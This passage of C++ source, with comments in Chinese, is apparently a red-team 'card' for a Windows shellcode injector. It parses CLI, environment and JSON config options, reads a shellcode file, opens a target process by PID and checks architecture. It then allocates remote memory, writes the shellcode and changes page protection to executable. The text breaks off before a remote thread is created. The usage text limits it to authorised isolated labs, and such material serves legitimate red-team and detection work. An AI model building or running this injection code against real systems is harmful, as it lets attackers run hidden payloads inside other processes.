            const unsigned char c = static_cast<unsigned char>(s_[pos_++]);
            if (c == '"') return true;
            if (c < 0x20) return fail("unescaped control character in string");
            if (c != '\\') { out.push_back(static_cast<char>(c)); continue; }
            if (pos_ >= s_.size()) return fail("unterminated escape");
            const char e = s_[pos_++];
            switch (e) {
                case '"': out.push_back('"'); break;
                case '\\': out.push_back('\\'); break;
                case '/': out.push_back('/'); break;
                case 'b': out.push_back('\b'); break;
                case 'f': out.push_back('\f'); break;
                case 'n': out.push_back('\n'); break;
                case 'r': out.push_back('\r'); break;
                case 't': out.push_back('\t'); break;
                case 'u': {
                    unsigned hi = 0;
                    if (!parse_hex4(hi)) return false;
                    uint32_t cp = hi;
                    if (hi >= 0xD800u && hi <= 0xDBFFu) {
                        // 高代理项必须紧跟 \u 低代理项，否则按非法 JSON 拒绝
                        if (pos_ + 1 >= s_.size() || s_[pos_] != '\\' || s_[pos_ + 1] != 'u') {
                            return fail("lone high surrogate in \\u escape");
                        }
                        pos_ += 2;
                        unsigned lo = 0;
                        if (!parse_hex4(lo)) return false;
                        if (lo < 0xDC00u || lo > 0xDFFFu) return fail("invalid low surrogate in \\u escape");
                        cp = 0x10000u + ((hi - 0xD800u) << 10) + (lo - 0xDC00u);
                    } else if (hi >= 0xDC00u && hi <= 0xDFFFu) {
                        return fail("lone low surrogate in \\u escape");
                    }
                    append_utf8(out, cp);
                    break;
                }
                default: return fail("invalid escape sequence");
            }
        }
        return fail("unterminated string");
    }

    bool parse_number(std::string& out) {
        const size_t start = pos_;
        if (pos_ < s_.size() && s_[pos_] == '-') ++pos_;
        if (pos_ >= s_.size()) return fail("truncated number");
        if (s_[pos_] == '0') {
            ++pos_;
        } else if (s_[pos_] >= '1' && s_[pos_] <= '9') {
            while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;
        } else {
            return fail("invalid number");
        }
        if (pos_ < s_.size() && s_[pos_] == '.') {
            ++pos_;
            if (pos_ >= s_.size() || s_[pos_] < '0' || s_[pos_] > '9') return fail("invalid number fraction");
            while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;
        }
        if (pos_ < s_.size() && (s_[pos_] == 'e' || s_[pos_] == 'E')) {
            ++pos_;
            if (pos_ < s_.size() && (s_[pos_] == '+' || s_[pos_] == '-')) ++pos_;
            if (pos_ >= s_.size() || s_[pos_] < '0' || s_[pos_] > '9') return fail("invalid number exponent");
            while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;
        }
        out = s_.substr(start, pos_ - start);
        return true;
    }

    bool parse_literal(const char* lit) {
        const size_t n = std::strlen(lit);
        if (s_.compare(pos_, n, lit) != 0) return fail("invalid literal");
        pos_ += n;
        return true;
    }

    // 跳过任意 JSON 值（用于忽略未知字段）；容器深度由 parse_object/parse_array 自己计数
    bool skip_value() {
        ws();
        if (pos_ >= s_.size()) return fail("unexpected end of input");
        const char c = s_[pos_];
        if (c == '"') { std::string tmp; return parse_string(tmp); }
        if (c == '{') return parse_object(nullptr, nullptr, nullptr);
        if (c == '[') return parse_array();
        if (c == 't') return parse_literal("true");
        if (c == 'f') return parse_literal("false");
        if (c == 'n') return parse_literal("null");
        std::string tmp;
        return parse_number(tmp);
    }

    bool parse_array() {
        // 调用方已保证当前字符为 '['
        if (++depth_ > kMaxJsonDepth) return fail("JSON nesting too deep");
        ++pos_;
        ws();
        if (pos_ < s_.size() && s_[pos_] == ']') { ++pos_; --depth_; return true; }
        while (true) {
            if (!skip_value()) { --depth_; return false; }
            ws();
            if (pos_ >= s_.size()) { --depth_; return fail("unterminated array"); }
            if (s_[pos_] == ',') { ++pos_; ws(); continue; }
            if (s_[pos_] == ']') { ++pos_; --depth_; return true; }
            --depth_;
            return fail("expected ',' or ']' in array");
        }
    }

    // out/known/unknown 为空时只做语法检查（用于跳过未知字段的嵌套结构）
    bool parse_object(std::map<std::string, JsonValue>* out, const std::set<std::string>* known, size_t* unknown) {
        if (++depth_ > kMaxJsonDepth) return fail("JSON nesting too deep");
        ++pos_;  // 跳过 '{'
        ws();
        if (pos_ < s_.size() && s_[pos_] == '}') { ++pos_; --depth_; return true; }
        while (true) {
            ws();
            std::string key;
            if (!parse_string(key)) { --depth_; return false; }
            if (out && out->find(key) != out->end()) { --depth_; return fail("duplicate key in object"); }
            ws();
            if (pos_ >= s_.size() || s_[pos_] != ':') { --depth_; return fail("expected ':' after key"); }
            ++pos_;
            ws();
            if (pos_ >= s_.size()) { --depth_; return fail("unexpected end of input"); }
            const bool collect = out && known && known->find(key) != known->end();
            const char c = s_[pos_];
            JsonValue val;
            bool ok = false;
            if (c == '"') {
                ok = parse_string(val.text);
                val.type = JsonValue::Type::String;
            } else if (c == '{' || c == '[') {
                ok = skip_value();
                val.type = JsonValue::Type::Other;
            } else if (c == 't' || c == 'f') {
                ok = parse_literal(c == 't' ? "true" : "false");
                val.type = JsonValue::Type::Bool;
            } else if (c == 'n') {
                ok = parse_literal("null");
                val.type = JsonValue::Type::Null;
            } else {
                ok = parse_number(val.text);
                val.type = JsonValue::Type::Number;
            }
            if (!ok) { --depth_; return false; }
            if (collect) {
                (*out)[key] = val;
            } else if (out && unknown) {
                ++(*unknown);  // 未知字段只计数，不打印字段值与字段名
            }
            ws();
            if (pos_ >= s_.size()) { --depth_; return fail("unterminated object"); }
            if (s_[pos_] == ',') { ++pos_; continue; }
            if (s_[pos_] == '}') { ++pos_; --depth_; return true; }
            --depth_;
            return fail("expected ',' or '}' in object");
        }
    }
};

std::string parse_json_object(const std::string& input, const std::set<std::string>& known,
                              std::map<std::string, JsonValue>& out, size_t& unknown) {
    JsonReader r(input);
    if (!r.parse_top(out, known, unknown)) return r.error();
    return std::string();
}

// ---------------- 文件读取（配置与 shellcode 共用） ----------------
enum class FileResult { Ok, NotFound, AccessDenied, InvalidPath, TooLarge, IoError };

std::string narrow_to_utf8(const wchar_t* w) {
    if (!w) return std::string();
    const int n = WideCharToMultiByte(CP_UTF8, 0, w, -1, nullptr, 0, nullptr, nullptr);
    if (n <= 0) return std::string();
    std::string s(static_cast<size_t>(n), '\0');
    WideCharToMultiByte(CP_UTF8, 0, w, -1, &s[0], n, nullptr, nullptr);
    if (!s.empty() && s.back() == '\0') s.pop_back();
    return s;
}

bool utf8_to_wide(const std::string& s, std::wstring& out) {
    if (s.empty()) return false;
    const int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), static_cast<int>(s.size()), nullptr, 0);
    if (n <= 0) return false;
    out.resize(static_cast<size_t>(n));
    MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), static_cast<int>(s.size()), &out[0], n);
    return true;
}

// 以只读方式整文件读取，先检查大小上限再分配缓冲区；out 在 Ok 时恰为文件字节
FileResult read_file_limited(const std::string& path_utf8, size_t max_bytes, std::vector<uint8_t>& out,
                             uint64_t& size_out, DWORD& winerr) {
    out.clear();
    size_out = 0;
    winerr = 0;
    std::wstring wpath;
    if (!utf8_to_wide(path_utf8, wpath) || wpath.size() > kMaxPathChars) {
        winerr = ERROR_INVALID_PARAMETER;
        return FileResult::InvalidPath;
    }
    HANDLE h = CreateFileW(wpath.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        winerr = GetLastError();
        if (winerr == ERROR_FILE_NOT_FOUND || winerr == ERROR_PATH_NOT_FOUND) return FileResult::NotFound;
        if (winerr == ERROR_ACCESS_DENIED) return FileResult::AccessDenied;
        return FileResult::IoError;
    }
    struct FileCloser { HANDLE h; ~FileCloser() { if (h != INVALID_HANDLE_VALUE) CloseHandle(h); } } closer{h};

    LARGE_INTEGER sz;
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0) {
        winerr = GetLastError();
        return FileResult::IoError;
    }
    size_out = static_cast<uint64_t>(sz.QuadPart);
    if (size_out > max_bytes) return FileResult::TooLarge;
    out.resize(static_cast<size_t>(size_out));
    size_t done = 0;
    while (done < out.size()) {
        DWORD want = static_cast<DWORD>(std::min<size_t>(out.size() - done, 1u << 20));
        DWORD got = 0;
        if (!ReadFile(h, out.data() + done, want, &got, nullptr)) {
            winerr = GetLastError();
            out.clear();
            return FileResult::IoError;
        }
        if (got == 0) {
            // 文件在读取期间被截断：按读取失败处理，不做部分写入
            winerr = ERROR_HANDLE_EOF;
            out.clear();
            return FileResult::IoError;
        }
        done += got;
    }
    return FileResult::Ok;
}

// ---------------- 配置与命令行 ----------------
struct CliOptions {
    bool help = false;
    bool selftest = false;
    bool has_pid = false;
    bool has_shellcode = false;
    bool has_log_level = false;
    bool has_config = false;
    bool has_mode = false;
    bool has_wait_ms = false;
    uint32_t pid = 0;
    int mode = kModeRwThenRx;  // 默认先 RW 后 RX，减少 RWX 页；--mode rwx 为对照基线
    uint32_t wait_ms = kDefaultWaitMs;
    std::string shellcode_file;
    std::string log_level;
    std::string config_path;
};

struct EnvValues {
    bool has_pid = false;
    uint32_t pid = 0;
    bool has_shellcode = false;
    std::string shellcode_file;
    bool has_log_level = false;
    std::string log_level;
    bool has_config = false;
    std::string config_path;
};

struct JsonConfig {
    bool has_pid = false;
    uint32_t pid = 0;
    bool has_shellcode = false;
    std::string shellcode_file;
    bool has_log_level = false;
    std::string log_level;
    size_t unknown_count = 0;
};

struct Options {
    uint32_t pid = 0;
    int mode = kModeRwThenRx;
    uint32_t wait_ms = kDefaultWaitMs;
    std::string shellcode_file;
    bool selftest = false;
};

void print_usage() {
    std::printf(
        "CreateRemoteThread写Shellcode (R-C2X-15) - 仅限已授权隔离靶场/自有测试虚拟机\n"
        "用法:\n"
        "  CreateRemoteThread写Shellcode [options]\n"
        "选项:\n"
        "  --pid <TARGET_PID>        目标进程 PID（覆盖 CSKF_TARGET_PID / target_pid / 默认 1234）\n"
        "  --shellcode <file>        自备无害 shellcode 原始字节文件（1 B–16 MiB）\n"
        "  --log-level <LEVEL>       DEBUG | INFO | WARN | ERROR（默认 INFO）\n"
        "  --config <file>           JSON 配置路径（默认 ./cskf.json，显式指定但不存在则退出 1）\n"
        "  --mode <rwx|rw-then-rx>   内存权限路径（默认 rw-then-rx：先 PAGE_READWRITE，写后改 PAGE_EXECUTE_READ）\n"
        "  --wait-ms <ms>            等待远程线程超时，100–600000（默认 5000）\n"
        "  --selftest                只校验配置、shellcode 文件与日志格式，不打开/注入任何进程\n"
        "  --help                    显示本帮助并退出 0\n"
        "环境变量: CSKF_TARGET_PID, CSKF_SHELLCODE_FILE, CSKF_LOG_LEVEL, CSKF_CONFIG\n"
        "退出码: 0 成功 | 1 参数/未找到 | 2 超时/内部错误 | 3 校验失败 | 4 权限不足\n");
}

enum class NumResult { Ok, BadFormat, Overflow };

NumResult parse_u32_decimal(const std::string& s, uint32_t& out) {
    if (s.empty()) return NumResult::BadFormat;
    uint64_t v = 0;
    for (char c : s) {
        if (c < '0' || c > '9') return NumResult::BadFormat;
        v = v * 10u + static_cast<uint64_t>(c - '0');
        if (v > 0xFFFFFFFFull) return NumResult::Overflow;
    }
    out = static_cast<uint32_t>(v);
    return NumResult::Ok;
}

bool parse_cli(int argc, char** argv, CliOptions& cli, std::string& err) {
    for (int i = 1; i < argc; ++i) {
        std::string arg = argv[i];
        if (arg == "--help" || arg == "-h") { cli.help = true; continue; }
        if (arg == "--selftest") { cli.selftest = true; continue; }
        if (arg.size() < 3 || arg.compare(0, 2, "--") != 0) {
            err = "unknown argument: " + arg;
            return false;
        }
        std::string name;
        std::string value;
        const size_t eq = arg.find('=');
        if (eq != std::string::npos) {
            name = arg.substr(0, eq);
            value = arg.substr(eq + 1);
        } else {
            name = arg;
        }
        // 先确认选项名，再决定是否需要读取下一个 argv，避免未知参数被误报为“缺值”
        const bool known_option = (name == "--pid" || name == "--shellcode" || name == "--log-level" ||
                                   name == "--config" || name == "--mode" || name == "--wait-ms");
        if (!known_option) {
            err = "unknown argument: " + name;
            return false;
        }
        if (eq == std::string::npos) {
            if (i + 1 >= argc) {
                err = "missing value for " + name;
                return false;
            }
            value = argv[++i];
        }
        if (name == "--pid") {
            uint32_t v = 0;
            if (parse_u32_decimal(value, v) != NumResult::Ok) {
                err = "--pid must be a decimal uint32";
                return false;
            }
            cli.has_pid = true;
            cli.pid = v;
        } else if (name == "--shellcode") {
            if (value.empty()) { err = "--shellcode must not be empty"; return false; }
            cli.has_shellcode = true;
            cli.shellcode_file = value;
        } else if (name == "--log-level") {
            cli.has_log_level = true;
            cli.log_level = value;
        } else if (name == "--config") {
            if (value.empty()) { err = "--config must not be empty"; return false; }
            cli.has_config = true;
            cli.config_path = value;
        } else if (name == "--mode") {
            if (value == "rwx") cli.mode = kModeRwx;
            else if (value == "rw-then-rx") cli.mode = kModeRwThenRx;
            else { err = "--mode must be rwx or rw-then-rx"; return false; }
            cli.has_mode = true;
        } else if (name == "--wait-ms") {
            uint32_t v = 0;
            if (parse_u32_decimal(value, v) != NumResult::Ok || v < kMinWaitMs || v > kMaxWaitMs) {
                err = "--wait-ms must be 100..600000";
                return false;
            }
            cli.has_wait_ms = true;
            cli.wait_ms = v;
        } else {
            err = "unknown option: " + name;
            return false;
        }
    }
    return true;
}

bool log_level_valid(const std::string& s) {
    return s == "DEBUG" || s == "INFO" || s == "WARN" || s == "ERROR";
}

// 读 JSON 配置；返回值 0 表示成功（may be empty），否则为最终退出码
int load_json_config(const std::string& path, bool explicit_path, JsonConfig& cfg) {
    if (path.empty()) return 0;
    std::wstring wpath;
    if (!utf8_to_wide(path, wpath) || wpath.size() > kMaxPathChars) {
        emit_log("ERROR", "config.load", 1, "config path is invalid or longer than 260 characters",
                 err_code("E_ARG", "config path"), -1, -1);
        return 1;
    }
    std::vector<uint8_t> data;
    uint64_t size = 0;
    DWORD winerr = 0;
    const FileResult fr = read_file_limited(path, kMaxConfigBytes, data, size, winerr);
    if (fr == FileResult::NotFound) {
        if (explicit_path) {
            emit_log("ERROR", "config.load", 1, "explicit config file not found: " + path,
                     err_code("E_ARG", "config file not found"), -1, -1);
            return 1;
        }
        return 0;  // 默认路径不存在时跳过文件层
    }
    if (fr == FileResult::AccessDenied) {
        if (explicit_path) {
            emit_log("ERROR", "config.load", 1, "explicit config file is not readable",
                     err_win("E_ARG", "config file not readable", winerr), -1, -1);
            return 1;
        }
        emit_log("ERROR", "config.load", 4, "default config file is not readable",
                 err_win("E_PERM", "config file access denied", winerr), -1, -1);
        return 4;
    }
    if (fr == FileResult::TooLarge) {
        emit_log("ERROR", "config.load", 3, "config file exceeds 1 MiB",
                 err_code("E_JSON", "config file exceeds 1048576 bytes"), -1, -1);
        return 3;
    }
    if (fr != FileResult::Ok) {
        emit_log("ERROR", "config.load", 1, "config file could not be read",
                 err_win("E_ARG", "config read failed", winerr), -1, -1);
        return 1;
    }
    if (data.empty()) {
        emit_log("ERROR", "config.load", 3, "config file is empty",
                 err_code("E_JSON", "empty JSON document"), -1, -1);
        return 3;
    }
    if (data.size() >= 3 && data[0] == 0xEF && data[1] == 0xBB && data[2] == 0xBF) {
        emit_log("ERROR", "config.load", 3, "config file has UTF-8 BOM",
                 err_code("E_JSON", "BOM not allowed"), -1, -1);
        return 3;
    }
    const std::string text(reinterpret_cast<const char*>(data.data()), data.size());
    if (!is_valid_utf8(text)) {
        emit_log("ERROR", "config.load", 3, "config file is not valid UTF-8",
                 err_code("E_JSON", "invalid UTF-8"), -1, -1);
        return 3;
    }

    const std::set<std::string> known = {"target_pid", "shellcode_file", "log_level"};
    std::map<std::string, JsonValue> fields;
    size_t unknown = 0;
    const std::string perr = parse_json_object(text, known, fields, unknown);
    if (!perr.empty()) {
        emit_log("ERROR", "config.load", 3, "config JSON rejected: " + perr,
                 err_code("E_JSON", perr), -1, -1);
        return 3;
    }
    cfg.unknown_count = unknown;

    const auto it_pid = fields.find("target_pid");
    if (it_pid != fields.end()) {
        if (it_pid->second.type != JsonValue::Type::Number) {
            emit_log("ERROR", "config.load", 3, "target_pid in config is not an integer",
                     err_code("E_VERIFY", "target_pid type mismatch"), -1, -1);
            return 3;
        }
        const std::string& tok = it_pid->second.text;
        if (tok.find_first_of(".eE-") != std::string::npos) {
            // 小数、指数或负数都不是合法的 uint32 PID：前两者按类型/取值校验失败，负数按越界
            const bool negative = !tok.empty() && tok[0] == '-';
            emit_log("ERROR", "config.load", negative ? 1 : 3,
                     negative ? "target_pid in config is out of range" : "target_pid in config is not a positive integer",
                     err_code(negative ? "E_ARG" : "E_VERIFY", "target_pid"), -1, -1);
            return negative ? 1 : 3;
        }
        uint32_t v = 0;
        const NumResult nr = parse_u32_decimal(tok, v);
        if (nr == NumResult::Overflow) {
            emit_log("ERROR", "config.load", 1, "target_pid in config is out of range",
                     err_code("E_ARG", "target_pid > 4294967295"), -1, -1);
            return 1;
        }
        if (nr != NumResult::Ok) {
            emit_log("ERROR", "config.load", 3, "target_pid in config is not an integer",
                     err_code("E_VERIFY", "target_pid type mismatch"), -1, -1);
            return 3;
        }
        cfg.has_pid = true;
        cfg.pid = v;
    }

    const auto it_sc = fields.find("shellcode_file");
    if (it_sc != fields.end()) {
        if (it_sc->second.type != JsonValue::Type::String) {
            emit_log("ERROR", "config.load", 3, "shellcode_file in config is not a string",
                     err_code("E_VERIFY", "shellcode_file type mismatch"), -1, -1);
            return 3;
        }
        cfg.has_shellcode = true;
        cfg.shellcode_file = it_sc->second.text;
    }

    const auto it_lv = fields.find("log_level");
    if (it_lv != fields.end()) {
        if (it_lv->second.type != JsonValue::Type::String) {
            emit_log("ERROR", "config.load", 3, "log_level in config is not a string",
                     err_code("E_VERIFY", "log_level type mismatch"), -1, -1);
            return 3;
        }
        cfg.has_log_level = true;
        cfg.log_level = it_lv->second.text;
    }
    return 0;
}

// ---------------- RAII 守卫：句柄与远程分配 ----------------
struct HandleGuard {
    HANDLE h = nullptr;
    HandleGuard() = default;
    ~HandleGuard() { if (h) CloseHandle(h); }
    HandleGuard(const HandleGuard&) = delete;
    HandleGuard& operator=(const HandleGuard&) = delete;
    void reset(HANDLE x) {
        if (h) CloseHandle(h);
        h = x;
    }
};

struct RemoteMemGuard {
    HANDLE proc = nullptr;
    void* base = nullptr;
    ~RemoteMemGuard() {
        // 兜底释放：正常路径和已知失败路径都会显式释放并 disarm，仅在异常退出时走到这里
        if (proc && base) VirtualFreeEx(proc, base, 0, MEM_RELEASE);
    }
    void disarm() { base = nullptr; }
};

// 释放远程分配：VirtualFreeEx(MEM_RELEASE) 时 dwSize 必须为 0，lpAddress 必须是 VirtualAllocEx 返回的基址。
// 成功记 cleanup.freed；失败时若目标进程已退出则由系统回收并按成功清理处理，否则返回 false。
bool release_remote(RemoteMemGuard& rm) {
    if (!rm.base) return true;
    const ULONGLONG t0 = GetTickCount64();
    if (VirtualFreeEx(rm.proc, rm.base, 0, MEM_RELEASE)) {
        rm.disarm();
        emit_log("INFO", "cleanup.freed", 0, "remote allocation released with MEM_RELEASE", std::string(), -1,
                 elapsed_ms(t0));
        return true;
    }
    const DWORD e = GetLastError();
    DWORD proc_code = 0;
    const bool target_gone = GetExitCodeProcess(rm.proc, &proc_code) && proc_code != STILL_ACTIVE;
    rm.disarm();  // 已经尝试过释放，解除守卫避免析构重复调用
    if (target_gone) {
        emit_log("WARN", "cleanup.freed", 0,
                 "VirtualFreeEx failed; target process already exited, memory reclaimed by OS",
                 err_win("E_OK", "VirtualFreeEx failed", e), -1, elapsed_ms(t0));
        return true;
    }
    emit_log("ERROR", "cleanup.freed", 2, "VirtualFreeEx failed; remote memory may remain allocated in target",
             err_win("E_INTERNAL", "VirtualFreeEx failed", e), -1, elapsed_ms(t0));
    return false;
}

// ---------------- shellcode 文件读取 ----------------
int load_payload(const std::string& path, std::vector<uint8_t>& bytes) {
    const ULONGLONG t0 = GetTickCount64();
    uint64_t size = 0;
    DWORD e = 0;
    const FileResult fr = read_file_limited(path, kMaxPayloadBytes, bytes, size, e);
    if (fr == FileResult::NotFound) {
        emit_log("ERROR", "payload.load", 1, "shellcode file not found", err_win("E_NOT_FOUND", "open", e), -1,
                 elapsed_ms(t0));
        return 1;
    }
    if (fr == FileResult::AccessDenied) {
        emit_log("ERROR", "payload.load", 4, "shellcode file access denied", err_win("E_PERM", "open", e), -1,
                 elapsed_ms(t0));
        return 4;
    }
    if (fr == FileResult::InvalidPath) {
        emit_log("ERROR", "payload.load", 1, "shellcode path is empty, invalid UTF-8 or longer than 260 characters",
                 err_code("E_ARG", "shellcode_file path"), -1, elapsed_ms(t0));
        return 1;
    }
    if (fr == FileResult::TooLarge) {
        emit_log("ERROR", "payload.load", 3, "shellcode file exceeds 16 MiB limit",
                 err_code("E_VERIFY", "payload exceeds 16777216 bytes"), -1, elapsed_ms(t0));
        return 3;
    }
    if (fr != FileResult::Ok) {
        emit_log("ERROR", "payload.load", 2, "shellcode file read failed", err_win("E_INTERNAL", "read", e), -1,
                 elapsed_ms(t0));
        return 2;
    }
    if (bytes.empty()) {
        emit_log("ERROR", "payload.load", 3, "shellcode file is empty", err_code("E_VERIFY", "payload is 0 bytes"),
                 -1, elapsed_ms(t0));
        return 3;
    }
    emit_log("INFO", "payload.loaded", 0, "shellcode loaded: " + std::to_string(bytes.size()) + " bytes",
             std::string(), static_cast<int>(bytes.size()), elapsed_ms(t0));
    return 0;
}

// ---------------- 离线自检：不打开进程、不注入 ----------------
int run_selftest(const Options& opt, const std::vector<uint8_t>& payload) {
    emit_log("INFO", "selftest.begin", 0, "selftest: config/payload/log checks only; no process opened");
    // 用同一套 build_log_line 生成一条样例，再用 JSON 解析器回读，验证字段与转义仍是合法扁平 JSON 对象
    const std::string sample = build_log_line("INFO", "selftest.sample", 0, "json log \"format\" sample",
                                              "E_OK: sample \"err\"", 12, 3);
    const std::set<std::string> log_fields = {"ts", "level", "component", "event", "session_id", "task_id", "rc",
                                              "msg", "err", "bytes", "duration_ms"};
    std::map<std::string, JsonValue> fields;
    size_t unknown = 0;
    const std::string perr = parse_json_object(sample, log_fields, fields, unknown);
    const bool ok = perr.empty() && unknown == 0 && fields.count("ts") && fields.count("level") &&
                    fields.count("component") && fields.count("event") && fields.count("session_id") &&
                    fields.count("task_id") && fields.count("rc") && fields.count("msg") &&
                    fields.count("err") && fields.count("bytes") && fields.count("duration_ms");
    if (!ok) {
        emit_log("ERROR", "selftest.log", 3, "log JSON line self-check failed",
                 err_code("E_VERIFY", perr.empty() ? "missing log fields" : perr), -1, -1);
        return 3;
    }
    emit_log("INFO", "selftest.log", 0, "log JSON line self-check ok",
             std::string(), static_cast<int>(sample.size()), -1);
    emit_log("INFO", "selftest.ok", 0,
             "selftest ok: pid=" + std::to_string(opt.pid) + " mode=" +
                 (opt.mode == kModeRwx ? "rwx" : "rw-then-rx") + " wait_ms=" + std::to_string(opt.wait_ms) +
                 " payload_bytes=" + std::to_string(payload.size()) + " (no injection performed)");
    return 0;
}

// ---------------- 注入主流程 ----------------
int run_inject(const Options& opt, const std::vector<uint8_t>& payload) {
    const size_t payload_size = payload.size();
    // 句柄权限：CreateRemoteThread 文档要求 CREATE_THREAD | QUERY_INFORMATION | VM_OPERATION | VM_WRITE |
    // VM_READ；IsWow64Process2 需要 QUERY_INFORMATION（或 QUERY_LIMITED_INFORMATION）；VirtualProtectEx/
    // VirtualFreeEx/VirtualAllocEx 需要 VM_OPERATION；WriteProcessMemory 需要 VM_WRITE | VM_OPERATION。
    // 合计 0x2 | 0x400 | 0x8 | 0x10 | 0x20 = 0x43A，不申请 PROCESS_ALL_ACCESS，尽量最小化。
    const DWORD access = PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | PROCESS_VM_OPERATION |
                         PROCESS_VM_READ | PROCESS_VM_WRITE;

    // 声明顺序决定析构顺序：rm 先于 thread、thread 先于 proc，即“释放远程内存 -> 关闭线程句柄 -> 关闭进程句柄”
    HandleGuard proc;
    HandleGuard thread;
    RemoteMemGuard rm;

    // 1. OpenProcess
    {
        const ULONGLONG t0 = GetTickCount64();
        proc.reset(OpenProcess(access, FALSE, opt.pid));
        if (!proc.h) {
            const DWORD e = GetLastError();
            int rc = 2;
            const char* code = "E_INTERNAL";
            if (e == ERROR_ACCESS_DENIED) { rc = 4; code = "E_PERM"; }
            else if (e == ERROR_INVALID_PARAMETER) { rc = 1; code = "E_ARG"; }
            emit_log("ERROR", "openprocess.fail", rc, "OpenProcess failed: pid=" + std::to_string(opt.pid),
                     err_win(code, "OpenProcess failed", e), -1, elapsed_ms(t0));
            return rc;
        }
        emit_log("INFO", "openprocess.ok", 0,
                 "process opened: pid=" + std::to_string(opt.pid) + " access=" + hex_ul(access), std::string(), -1,
                 elapsed_ms(t0));
    }

    // 2. 架构一致性：注入端与目标的有效机器类型都必须是 AMD64
    {
        USHORT cur_proc = 0, cur_native = 0, tgt_proc = 0, tgt_native = 0;
        if (!IsWow64Process2(GetCurrentProcess(), &cur_proc, &cur_native)) {
            const DWORD e = GetLastError();
            const int rc = (e == ERROR_ACCESS_DENIED) ? 4 : 2;
            emit_log("ERROR", "arch.fail", rc, "IsWow64Process2 failed on current process",
                     err_win(rc == 4 ? "E_PERM" : "E_INTERNAL", "IsWow64Process2(current)", e), -1, -1);
            return rc;
        }
        if (!IsWow64Process2(proc.h, &tgt_proc, &tgt_native)) {
            const DWORD e = GetLastError();
            const int rc = (e == ERROR_ACCESS_DENIED) ? 4 : 2;
            emit_log("ERROR", "arch.fail", rc, "IsWow64Process2 failed on target process",
                     err_win(rc == 4 ? "E_PERM" : "E_INTERNAL", "IsWow64Process2(target)", e), -1, -1);
            return rc;
        }
        // ProcessMachine 非 UNKNOWN 表示 WOW64 进程（值为其客户机架构）；UNKNOWN 表示本机架构，取 NativeMachine
        const USHORT cur_eff = (cur_proc != IMAGE_FILE_MACHINE_UNKNOWN) ? cur_proc : cur_native;
        const USHORT tgt_eff = (tgt_proc != IMAGE_FILE_MACHINE_UNKNOWN) ? tgt_proc : tgt_native;
        if (cur_eff != IMAGE_FILE_MACHINE_AMD64) {
            emit_log("ERROR", "arch.fail", 3, "injector is not x64; build this card with an x64 toolchain",
                     err_code("E_VERIFY", "injector machine=" + hex_ul(cur_eff) + ", expected 0x8664"), -1, -1);
            return 3;
        }
        if (tgt_eff != cur_eff) {
            emit_log("ERROR", "arch.fail", 3, "architecture mismatch between injector and target",
                     err_code("E_VERIFY", "injector=" + hex_ul(cur_eff) + " target=" + hex_ul(tgt_eff)), -1, -1);
            return 3;
        }
        emit_log("INFO", "arch.ok", 0,
                 "architecture match: injector=" + hex_ul(cur_eff) + " target=" + hex_ul(tgt_eff), std::string(), -1,
                 -1);
    }

    // 3. VirtualAllocEx：rwx 一次分配为 RWX；rw-then-rx 先分配 RW，写入后再改 RX
    {
        const ULONGLONG t0 = GetTickCount64();
        const DWORD initial_protect = (opt.mode == kModeRwx) ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE;
        void* remote = VirtualAllocEx(proc.h, nullptr, payload_size, MEM_COMMIT | MEM_RESERVE, initial_protect);
        if (!remote) {
            const DWORD e = GetLastError();
            const int rc = (e == ERROR_ACCESS_DENIED) ? 4 : 2;
            emit_log("ERROR", "alloc.fail", rc,
                     std::string("VirtualAllocEx failed: protect=") +
                         (opt.mode == kModeRwx ? "PAGE_EXECUTE_READWRITE" : "PAGE_READWRITE"),
                     err_win(rc == 4 ? "E_PERM" : "E_INTERNAL", "VirtualAllocEx", e), -1, elapsed_ms(t0));
            return rc;
        }
        rm.proc = proc.h;
        rm.base = remote;
        emit_log("INFO", "alloc.ok", 0,
                 std::string("remote memory allocated: protect=") +
                     (opt.mode == kModeRwx ? "PAGE_EXECUTE_READWRITE (0x40)" : "PAGE_READWRITE (0x04)") +
                     " size=" + std::to_string(payload_size),
                 std::string(), -1, elapsed_ms(t0));
    }

    // 4. WriteProcessMemory：整段可写才成功，必须检查实际写入字节数
    {
        const ULONGLONG t0 = GetTickCount64();
        SIZE_T written = 0;
        if (!WriteProcessMemory(proc.h, rm.base, payload.data(), payload.size(), &written)) {
            const DWORD e = GetLastError();
            const int rc = (e == ERROR_ACCESS_DENIED) ? 4 : 2;
            emit_log("ERROR", "write.fail", rc,
                     "WriteProcessMemory failed: written=" + std::to_string(written) + "/" +
                         std::to_string(payload_size),
                     err_win(rc == 4 ? "E_PERM" : "E_INTERNAL", "WriteProcessMemory", e), -1, elapsed_ms(t0));
            release_remote(rm);
            return rc;
        }
        if (written != payload_size) {
            emit_log("ERROR", "write.fail", 3,
                     "WriteProcessMemory wrote fewer bytes than requested: " + std::to_string(written) + "/" +
                         std::to_string(payload_size),
                     err_code("E_VERIFY", "short write"), -1, elapsed_ms(t0));
            release_remote(rm);
            return 3;
        }
        emit_log("INFO", "write.ok", 0, "shellcode bytes written to remote process",
                 std::string(), static_cast<int>(written), elapsed_ms(t0));
    }

    // 5. rw-then-rx 模式：写后把页保护改为 PAGE_EXECUTE_READ，并接收旧保护
    if (opt.mode == kModeRwThenRx) {
        const ULONGLONG t0 = GetTickCount64();
        DWORD old_protect = 0;
        // lpflOldProtect 不能为 NULL；成功时返回区域第一页的旧保护（此处应为 PAGE_READWRITE=0x04）
        if (!VirtualProtectEx(proc.h, rm.base, payload_size, PAGE_EXECUTE_READ, &old_protect)) {
            const DWORD e = GetLastError();
            const int rc = (e == ERROR_ACCESS_DENIED) ? 4 : 2;
            // 失败即中止：不创建远程线程，也不在 RW 页上“碰运气”执行；页仍为 PAGE_READWRITE，随后释放
            emit_log("ERROR", "protect.fail", rc,
                     "VirtualProtectEx to PAGE_EXECUTE_READ failed; no thread created, remote page stays RW until freed",
